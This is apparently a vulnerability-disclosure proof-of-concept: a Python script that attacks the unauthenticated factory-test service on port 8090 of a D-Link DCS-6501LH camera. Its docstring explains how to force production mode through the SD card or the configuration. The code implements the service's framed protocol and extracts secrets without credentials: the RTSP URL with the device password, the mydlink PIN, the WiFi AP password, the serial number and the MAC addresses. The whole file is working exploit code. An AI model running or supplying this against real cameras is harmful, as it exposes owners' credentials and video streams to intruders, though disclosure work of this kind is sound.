#!/usr/bin/env python3
"""PoC: unauthenticated factory-test service of the D-Link DCS-6501LH (TCP 8090).

The service exists only when the camera is in production mode at the moment the main
application starts. The script follows the required order:

    Step 0  control      send the same request BEFORE any state exists (expected: refused)
    Step 1  state        put the camera into production mode
    Step 2  effect       restart the camera so that the service is started
    Step 3  target       read-only factory commands on TCP 8090 (no credentials)

Read-only: the script never sends a command that writes configuration, formats media or
reboots the camera. Commands used: 24 (device info), 19 (RTSP URL with the device
password), 139 (PIN), 144 (WiFi AP password), 15 (serial number), 6 (MAC addresses).

Usage:
    poc.py <camera-ip> [--port 8090] [--yes]

    --yes    do not pause between steps (the camera must already be in production mode
             for step 3 to succeed)

Step 1 needs physical access to the camera (SD card) or its configuration:
    a) SD card: create the folder "productmode" in the root of the card and an empty file
       named "productmode.sh" inside it, insert the card; or
    b) configuration: set "Enable = 1" in section "[Production]" of the device configuration.
    Then power-cycle the camera (step 2).
"""
import socket
import sys
import time

PORT = 8090
MAGIC = b"\x55\xaa"


def frame(cmd, payload=b""):
    head = MAGIC + bytes((0, cmd, len(payload) >> 8, len(payload) & 0xFF)) + payload
    return head + bytes((sum(head) & 0xFF,))


def parse(data):
    if len(data) < 7 or data[:2] != MAGIC:
        return None
    ln = (data[4] << 8) | data[5]
    if len(data) < ln + 7:
        return None
    return data[3], data[ln + 6] == (sum(data[:ln + 6]) & 0xFF), data[6:6 + ln]


def command(ip, port, cmd, payload=b""):
    """Send one frame and return (status, text)."""
    try:
        s = socket.create_connection((ip, port), timeout=8)
    except OSError as exc:
        return "connect failed: %s" % exc.strerror, None
    try:
        s.settimeout(8)
        s.sendall(frame(cmd, payload))
        data = b""
        while len(data) < 4096:
            p = parse(data)
            if p:
                break
            chunk = s.recv(4096)
            if not chunk:
                break
            data += chunk
    except OSError as exc:
        return "i/o error: %s" % exc.strerror, None
    finally:
        s.close()
    p = parse(data)
    if not p:
        return "no valid reply", data
    return "replied", p[2].decode("latin1")


READ_COMMANDS = [
    (24, b"", "device information"),
    (19, b"", "RTSP URL including the device password"),
    (139, b'{"opt": 0}', "mydlink PIN code"),
    (144, b'{"opt": 0}', "WiFi AP password"),
    (15, b"", "serial number"),
    (6, b"", "MAC addresses"),
]


def pause(msg):
    print(msg)
    if "--yes" not in sys.argv:
        try:
            input("    press Enter when done ... ")
        except EOFError:
            pass
        print()


def main():
    args = [a for a in sys.argv[1:] if a != "--yes"]
    port = PORT
    if "--port" in args:
        i = args.index("--port")
        port = int(args[i + 1])
        del args[i:i + 2]
    if not args:
        print(__doc__)
        return 2
    ip = args[0]

    print("[step 0] control: request before the state exists")
    status, body = command(ip, port, 24)
    print("    command 24 -> %s%s" % (status, "" if body is None else " (the camera IS in production mode)"))

    pause("[step 1] state: create productmode/productmode.sh on the camera's SD card\n"
          "           (or [Production] Enable = 1 in its configuration)")
    pause("[step 2] effect: power-cycle the camera and wait until it has started")

    print("[step 3] target requests on TCP %d, no credentials" % port)
    # the server keeps four client slots and releases them with a delay; one command
    # per connection with a pause in between avoids being dropped as "pool full"
    hits = 0
    for n, (cmd, payload, what) in enumerate(READ_COMMANDS):
        if n:
            time.sleep(1.5)
        status, body = command(ip, port, cmd, payload)
        if body is None:
            print("    command %-3d (%s): %s" % (cmd, what, status))
            continue
        hits += 1
        print("    command %-3d (%s): %s" % (cmd, what, body))

    print()
    if hits:
        print("RESULT: factory-test service answered %d read commands without authentication" % hits)
        return 0
    print("RESULT: service not reachable (camera not in production mode)")
    return 1


if __name__ == "__main__":
    sys.exit(main())
